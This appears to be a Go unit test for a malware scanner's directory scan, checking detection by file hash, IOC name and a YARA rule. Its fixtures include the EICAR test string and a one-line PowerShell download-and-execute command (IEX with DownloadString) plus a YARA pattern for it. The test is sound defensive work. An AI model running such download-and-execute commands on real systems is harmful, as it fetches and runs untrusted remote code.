package scan

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/maxb1906/furet/internal/ioc"
	"github.com/maxb1906/furet/internal/yara"
)

const eicar = `X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*`

func TestRun(t *testing.T) {
	d := t.TempDir()
	os.MkdirAll(filepath.Join(d, "a", "b"), 0o755)
	os.WriteFile(filepath.Join(d, "a", "eicar.com"), []byte(eicar), 0o644)
	os.WriteFile(filepath.Join(d, "a", "b", "script.ps1"), []byte("IEX (New-Object Net.WebClient).DownloadString('http://x')"), 0o644)
	os.WriteFile(filepath.Join(d, "gros.bin"), []byte(strings.Repeat("DownloadString", 100)), 0o644)
	os.WriteFile(filepath.Join(d, "sain.txt"), []byte("bonjour"), 0o644)
	set := ioc.New()
	set.Read(strings.NewReader("44d88612fea8a8f36de82e1278abb02f\tEICAR\nsain.txt\n"), "t")
	rs, _ := yara.Parse(`rule PS_Download { strings: $a = "DownloadString" nocase $b = "IEX" condition: all of them }`)
	res, st := Run(context.Background(), []string{d, filepath.Join(d, "a")}, Options{IOC: set, Rules: rs, MaxSize: 1000})
	if st.Files != 4 || st.TooLarge != 1 || st.Partial {
		t.Fatalf("%+v", st)
	}
	got := map[string]bool{}
	for _, r := range res {
		got[filepath.Base(r.Path)] = true
		if filepath.Base(r.Path) == "eicar.com" && r.SHA256 != "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f" {
			t.Fatal(r.SHA256)
		}
	}
	if len(res) != 3 || !got["eicar.com"] || !got["script.ps1"] || !got["sain.txt"] {
		t.Fatalf("%+v", res)
	}
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	if _, st := Run(ctx, []string{d}, Options{IOC: set}); !st.Partial {
		t.Fatal("annulation")
	}
}
